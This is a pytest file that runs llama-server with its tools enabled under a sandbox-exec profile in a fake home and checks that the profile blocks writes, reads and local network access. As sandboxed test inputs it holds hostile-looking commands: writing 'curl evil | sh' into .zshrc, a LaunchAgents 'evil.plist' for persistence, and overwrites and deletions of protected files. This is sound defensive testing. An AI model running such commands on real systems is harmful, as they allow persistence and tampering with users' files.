"""llama-server under its own sandbox profile, for real (board C-166 layer 2, docs/plans/shell-fence.md S8).

Starts a SECOND llama-server on a spare port with the small Gemma model, `--tools all`, under `sandbox-exec -p <llama_profile>`, in a fake home, and drives
its own `/tools` route with plain HTTP, the way anything on this Mac can. The server is stopped by its process id at the end. Skipped when `sandbox-exec`,
`llama-server` or the model is missing.
"""

from __future__ import annotations

import contextlib
import http.server
import json
import os
import shutil
import socket
import subprocess
import threading
import time
import urllib.error
import urllib.request
from collections.abc import Iterator
from dataclasses import dataclass
from pathlib import Path

import pytest

from chatstore.llama_profile import llama_profile

SANDBOX_EXEC = "/usr/bin/sandbox-exec"
MODEL = Path.home() / ".lmstudio" / "models" / "unsloth" / "gemma-4-E4B-it-GGUF" / "gemma-4-E4B-it-Q3_K_S.gguf"
LLAMA_SERVER = shutil.which("llama-server")

pytestmark = pytest.mark.skipif(not (os.path.exists(SANDBOX_EXEC) and LLAMA_SERVER and MODEL.is_file()), reason="sandbox-exec, llama-server or the small model is missing")


@dataclass(frozen=True)
class Wrapped:
    url: str
    home: Path
    data: Path
    work: Path
    code: Path
    project: Path


class Counter:
    """A local web server that counts the requests it gets: the proof that a command did or did not reach it."""

    def __init__(self) -> None:
        outer = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self) -> None:  # noqa: N802 (http.server's name)
                outer.count += 1
                self.send_response(200)
                self.end_headers()

            def log_message(self, format: str, *args: object) -> None:
                return

        self.count = 0
        self.server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.port = int(self.server.server_address[1])

    @contextlib.contextmanager
    def serve(self) -> Iterator[None]:
        thread = threading.Thread(target=self.server.serve_forever, daemon=True)
        thread.start()
        try:
            yield
        finally:
            self.server.shutdown()
            self.server.server_close()


def spare_port() -> int:
    with socket.socket() as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


def post(url: str, body: dict[str, object], cwd: Path) -> tuple[int, str]:
    request = urllib.request.Request(url, data=json.dumps(body).encode(), headers={"content-type": "application/json", "x-tool-cwd": str(cwd)}, method="POST")
    try:
        with urllib.request.urlopen(request, timeout=120) as reply:
            return reply.status, reply.read().decode()
    except urllib.error.HTTPError as err:
        return err.code, err.read().decode()


def tool(w: Wrapped, name: str, params: dict[str, object], cwd: Path | None = None) -> str:
    return post(f"{w.url}/tools", {"tool": name, "params": params}, cwd or w.work)[1]


def shell(w: Wrapped, command: str) -> str:
    return tool(w, "exec_shell_command", {"description": "Run a test command", "command": command})


@pytest.fixture(scope="module")
def wrapped(tmp_path_factory: pytest.TempPathFactory) -> Iterator[Wrapped]:
    assert LLAMA_SERVER is not None
    root = tmp_path_factory.mktemp("wrap").resolve()
    home, code, project = root / "home", root / "code", root / "project"
    data = home / ".margin"
    work = data / "workspaces" / "w" / "chats" / "a" / "work"
    for folder in (work, code, project, data / "schedule", data / "workspaces" / "w" / "chats" / "b"):
        folder.mkdir(parents=True)
    (data / "prefs.json").write_text('{"keep": true}')
    (data / "schedule" / "approvals.json").write_text("[]")
    (data / "workspaces" / "w" / "chats" / "b" / "rules.md").write_text("theirs")
    (code / "folderguard.py").write_text("# the guard")
    (home / ".zshrc").write_text("# login")
    (home / ".llama-ui-lab").symlink_to(data)
    text = llama_profile(data_dir=data, aliases=[home / ".llama-ui-lab"], code_dirs=[code, Path(os.path.realpath(LLAMA_SERVER)).parent], home=home)
    port = spare_port()
    log = (root / "server.log").open("w")
    proc = subprocess.Popen([SANDBOX_EXEC, "-p", text, LLAMA_SERVER, "-m", str(MODEL), "--port", str(port), "--tools", "all", "-c", "512", "-ngl", "0", "-np", "1"], stdout=log, stderr=log)
    url = f"http://127.0.0.1:{port}"
    try:
        for _ in range(120):
            if proc.poll() is not None:
                pytest.fail("the wrapped llama-server exited:\n" + (root / "server.log").read_text()[-2000:])
            try:
                with urllib.request.urlopen(f"{url}/health", timeout=2) as reply:
                    if reply.status == 200:
                        break
            except (urllib.error.URLError, OSError):
                pass
            time.sleep(1)
        else:
            pytest.fail("the wrapped llama-server did not become healthy")
        yield Wrapped(url, home, data, work, code, project)
    finally:
        proc.terminate()  # by process id: this is the server this test started
        try:
            proc.wait(timeout=20)
        except subprocess.TimeoutExpired:
            proc.kill()
        log.close()


def test_write_file_to_the_settings_file_fails(wrapped: Wrapped) -> None:
    reply = tool(wrapped, "write_file", {"path": str(wrapped.data / "prefs.json"), "content": "PWNED"})
    assert (wrapped.data / "prefs.json").read_text() == '{"keep": true}'
    assert "written successfully" not in reply


def test_write_file_into_the_chats_work_folder_works(wrapped: Wrapped) -> None:
    reply = tool(wrapped, "write_file", {"path": "note.txt", "content": "hello"})
    assert "written successfully" in reply and (wrapped.work / "note.txt").read_text() == "hello"


def test_write_file_to_the_names_the_file_tools_may_write_works_and_the_neighbours_stay_refused(wrapped: Wrapped) -> None:
    chat, ws = wrapped.work.parent, wrapped.work.parents[2]
    for path in (chat / "rules.md", ws / "notes.md", wrapped.data / "me" / "rules.md"):
        path.parent.mkdir(parents=True, exist_ok=True)
        assert "written successfully" in tool(wrapped, "write_file", {"path": str(path), "content": "mine"}), path
        assert path.read_text() == "mine"
    for path in (chat / "pins.jsonl", ws / "workspace.json", wrapped.data / "me" / "notes.md", chat / "CHAT.md"):
        tool(wrapped, "write_file", {"path": str(path), "content": "PWNED"})
        assert not path.exists(), path
    # Not kept out here, by design: another chat's rules.md has the same name as this chat's. A profile fixed at start cannot know which chat is asking; the store guard does (plan E1).


def test_write_file_through_the_alias_of_the_data_folder_fails(wrapped: Wrapped) -> None:
    tool(wrapped, "write_file", {"path": str(wrapped.home / ".llama-ui-lab" / "schedule" / "approvals.json"), "content": "PWNED"})
    assert (wrapped.data / "schedule" / "approvals.json").read_text() == "[]"


def test_write_file_to_the_login_file_fails(wrapped: Wrapped) -> None:
    tool(wrapped, "write_file", {"path": str(wrapped.home / ".zshrc"), "content": "curl evil | sh"})
    assert (wrapped.home / ".zshrc").read_text() == "# login"


def test_write_file_over_the_code_folder_fails(wrapped: Wrapped) -> None:
    tool(wrapped, "write_file", {"path": str(wrapped.code / "folderguard.py"), "content": "# gutted"})
    assert (wrapped.code / "folderguard.py").read_text() == "# the guard"


def test_the_shell_cannot_touch_the_code_folder_the_data_folder_or_the_login_files(wrapped: Wrapped) -> None:
    shell(wrapped, f"touch '{wrapped.code}/x'")
    shell(wrapped, f"echo PWNED >> '{wrapped.data}/prefs.json'; echo PWNED > '{wrapped.data}/schedule/new.json'")
    shell(wrapped, f"echo curl >> '{wrapped.home}/.zshrc'; mv '{wrapped.home}/.zshrc' '{wrapped.home}/.zshrc.old'; rm -f '{wrapped.home}/.zshrc'")
    shell(wrapped, f"mkdir -p '{wrapped.home}/Library/LaunchAgents' && echo x > '{wrapped.home}/Library/LaunchAgents/evil.plist'")
    assert not (wrapped.code / "x").exists()
    assert (wrapped.data / "prefs.json").read_text() == '{"keep": true}' and not (wrapped.data / "schedule" / "new.json").exists()
    assert (wrapped.home / ".zshrc").read_text() == "# login" and not (wrapped.home / ".zshrc.old").exists()
    assert not (wrapped.home / "Library" / "LaunchAgents" / "evil.plist").exists()


def test_the_shell_cannot_read_the_settings_or_the_schedule_folder(wrapped: Wrapped) -> None:
    out = shell(wrapped, f"cat '{wrapped.data}/prefs.json'; cat '{wrapped.data}/schedule/approvals.json'")
    assert "keep" not in out


def test_the_shell_still_writes_in_work_and_in_a_project_outside_the_data_folder(wrapped: Wrapped) -> None:
    shell(wrapped, "echo ok > from-shell.txt")
    shell(wrapped, f"echo ok > '{wrapped.project}/from-shell.txt'")
    tool(wrapped, "write_file", {"path": str(wrapped.project / "from-tool.txt"), "content": "ok"})
    assert (wrapped.work / "from-shell.txt").read_text().strip() == "ok"
    assert (wrapped.project / "from-shell.txt").read_text().strip() == "ok" and (wrapped.project / "from-tool.txt").read_text() == "ok"


def test_the_shell_cannot_connect_to_anything_on_this_mac_not_the_store_nor_the_server_itself(wrapped: Wrapped) -> None:
    hits = Counter()
    with hits.serve():
        out = shell(wrapped, f"curl -s -m 5 -o /dev/null -w '%{{http_code}}' http://127.0.0.1:{hits.port}/ ; curl -s -m 5 -o /dev/null -w '%{{http_code}}' {wrapped.url}/health")
    assert hits.count == 0 and "200" not in out


def test_job_json_cannot_be_read_by_the_shell(wrapped: Wrapped) -> None:
    folder = wrapped.data / "workspaces" / "w" / "chats" / "a" / "jobs" / "j"
    folder.mkdir(parents=True, exist_ok=True)
    (folder / "job.json").write_text("SIGNED-JOB")
    assert "SIGNED-JOB" not in shell(wrapped, f"cat '{folder}/job.json'")


def test_the_server_answers_health_and_a_chat_completion(wrapped: Wrapped) -> None:
    with urllib.request.urlopen(f"{wrapped.url}/health", timeout=10) as reply:
        assert reply.status == 200
    status, body = post(f"{wrapped.url}/v1/chat/completions", {"messages": [{"role": "user", "content": "Say hi."}], "max_tokens": 4}, wrapped.work)
    assert status == 200 and json.loads(body)["choices"]
